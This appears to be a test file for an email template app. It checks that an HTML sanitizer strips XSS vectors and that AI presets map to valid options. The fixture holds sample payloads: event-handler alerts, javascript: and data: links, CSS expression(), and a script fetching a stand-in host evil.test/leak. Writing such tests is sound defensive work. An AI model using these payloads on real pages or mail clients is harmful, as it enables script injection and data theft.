import test from 'node:test';
import assert from 'node:assert/strict';
import { sanitizeEmailHtml } from '../src/services/htmlSanitizer';
import {
  EMAIL_SAFE_ALLOWED_ATTRS,
  EMAIL_SAFE_ALLOWED_TAGS,
  EMAIL_SAFE_DOMPURIFY_CONFIG,
  isSafeEmailHref,
  isSafeEmailImgSrc,
  sanitizeEmailInlineStyle,
} from '../../frontend/src/lib/emailSanitizer';
import {
  AI_TEMPLATE_PRESETS,
  DEFAULT_GEMINI_MODEL,
  EMAIL_FORMATS,
  EMAIL_TONES,
  GEMINI_MODELS,
  VISUAL_THEMES,
  WRITING_STYLES,
  resolveAiPreset,
} from '../../frontend/src/lib/templateOptions';

test('Phase 1 Sanitizer: preserves Northwind email tables, inline styles, img dimensions, links, and {{variables}} while stripping XSS', () => {
  const northwindHtml = `<!DOCTYPE html>
<html>
  <head>
    <style>
      body { margin: 0; padding: 0; background-color: #FFFDF9; }
      @import url("https://evil.test/steal.css");
    </style>
  </head>
  <body onload="alert('xss')" style="background-color:#FFFDF9;font-family:Arial,sans-serif;">
    <table width="600" cellpadding="0" cellspacing="0" border="0" style="margin:0 auto;background:#ffffff;border:1px solid #f0e4d7;">
      <thead>
        <tr>
          <th align="left" style="padding:16px;background:#B84D0D;color:#ffffff;">Northwind Global</th>
        </tr>
      </thead>
      <tbody>
        <tr>
          <td style="padding:24px;color:#1A1A1A;">
            <img src="https://cdn.northwind-demo.com/hampers.png" alt="Northwind Festive Hampers" width="552" height="220" style="display:block;border-radius:8px;" onerror="alert(1)" />
            <p style="font-size:15px;width:expression(alert(2));">Hi {{first_name}}, custom gifting for {{company}}.</p>
            <a href="https://northwind-demo.com/products" target="_blank" onclick="steal()" style="background:#F36F21;color:#fff;padding:12px 20px;">Explore Catalog</a>
            <a href="javascript:alert(3)">Bad JS Link</a>
            <a href="data:text/html,<script>alert(4)</script>">Bad Data Link</a>
            <a href="{{unsubscribe_url}}">Unsubscribe</a>
          </td>
        </tr>
      </tbody>
    </table>
    <script>fetch("https://evil.test/leak")</script>
    <svg onload="alert(9)"><circle cx="10" cy="10" r="5" /></svg>
  </body>
</html>`;

  const clean = sanitizeEmailHtml(northwindHtml);

  // Preserved email-safe structure & tokens
  assert.match(clean, /<table[^>]*width="600"/);
  assert.match(clean, /<thead>/);
  assert.match(clean, /<tbody>/);
  assert.match(clean, /<th[^>]*>Northwind Global<\/th>/);
  assert.match(clean, /<td[^>]*style="padding:24px;color:#1A1A1A;?"/);
  assert.match(clean, /<img[^>]*src="https:\/\/cdn\.northwind-demo\.com\/hampers\.png"/);
  assert.match(clean, /alt="Northwind Festive Hampers"/);
  assert.match(clean, /width="552"/);
  assert.match(clean, /height="220"/);
  assert.match(clean, /<a[^>]*href="https:\/\/northwind-demo\.com\/products"[^>]*target="_blank"/);
  assert.match(clean, /\{\{first_name\}\}/);
  assert.match(clean, /\{\{company\}\}/);
  assert.match(clean, /href="\{\{unsubscribe_url\}\}"/);

  // Stripped XSS vectors
  assert.equal(/<script/i.test(clean), false);
  assert.equal(/<svg/i.test(clean), false);
  assert.equal(/\bonload=|\bonerror=|\bonclick=/i.test(clean), false);
  assert.equal(/javascript:/i.test(clean), false);
  assert.equal(/data:text\/html/i.test(clean), false);
  assert.equal(/expression\(/i.test(clean), false);
  assert.equal(/@import/i.test(clean), false);

  // Frontend DOMPurify allowlist & attribute guards
  for (const tag of ['table', 'thead', 'tbody', 'tr', 'td', 'th', 'img', 'a']) {
    assert.ok(EMAIL_SAFE_ALLOWED_TAGS.includes(tag), `Expected ${tag} in DOMPurify allowlist`);
  }
  for (const attr of ['style', 'src', 'alt', 'width', 'height', 'href', 'target']) {
    assert.ok(EMAIL_SAFE_ALLOWED_ATTRS.includes(attr), `Expected ${attr} in DOMPurify attrs`);
  }
  assert.ok(EMAIL_SAFE_DOMPURIFY_CONFIG.FORBID_TAGS?.includes('script'));

  assert.equal(isSafeEmailHref('https://northwind-demo.com/products'), true);
  assert.equal(isSafeEmailHref('{{unsubscribe_url}}'), true);
  assert.equal(isSafeEmailHref('{$unsubscribe}'), true);
  assert.equal(isSafeEmailHref('javascript:alert(1)'), false);
  assert.equal(isSafeEmailHref('vbscript:msgbox(1)'), false);
  assert.equal(isSafeEmailHref('data:text/html,<script>alert(1)</script>'), false);

  assert.equal(isSafeEmailImgSrc('https://cdn.northwind-demo.com/hero.png'), true);
  assert.equal(isSafeEmailImgSrc('{{logo_url}}'), true);
  assert.equal(isSafeEmailImgSrc('javascript:alert(1)'), false);

  assert.equal(sanitizeEmailInlineStyle('color:#B84D0D;padding:12px;'), 'color:#B84D0D;padding:12px;');
  assert.equal(sanitizeEmailInlineStyle('width:expression(alert(1))'), '');
  assert.equal(sanitizeEmailInlineStyle('background:url(javascript:alert(1))'), '');
});

test('Phase 1 AI Presets: 4 presets map cleanly to valid formats, tones, styles, themes, and default Gemini model', () => {
  assert.deepEqual(
    AI_TEMPLATE_PRESETS.map((p) => p.id),
    ['professional', 'marketing', 'personal', 'announcement']
  );

  const validFormats = new Set(EMAIL_FORMATS.map((f) => f.value));
  const validTones = new Set(EMAIL_TONES.map((t) => t.value));
  const validStyles = new Set(WRITING_STYLES.map((s) => s.value));
  const validThemes = new Set(VISUAL_THEMES.map((v) => v.value));
  const validModels = new Set(GEMINI_MODELS.map((m) => m.value));

  for (const preset of AI_TEMPLATE_PRESETS) {
    assert.ok(validFormats.has(preset.format), `Invalid format on ${preset.id}`);
    assert.ok(validTones.has(preset.tone), `Invalid tone on ${preset.id}`);
    assert.ok(validStyles.has(preset.writingStyle), `Invalid writingStyle on ${preset.id}`);
    assert.ok(validThemes.has(preset.visualTheme), `Invalid visualTheme on ${preset.id}`);
    assert.equal(preset.geminiModel, DEFAULT_GEMINI_MODEL);
    assert.ok(validModels.has(preset.geminiModel));
    assert.deepEqual(resolveAiPreset(preset.id), preset);
  }
});
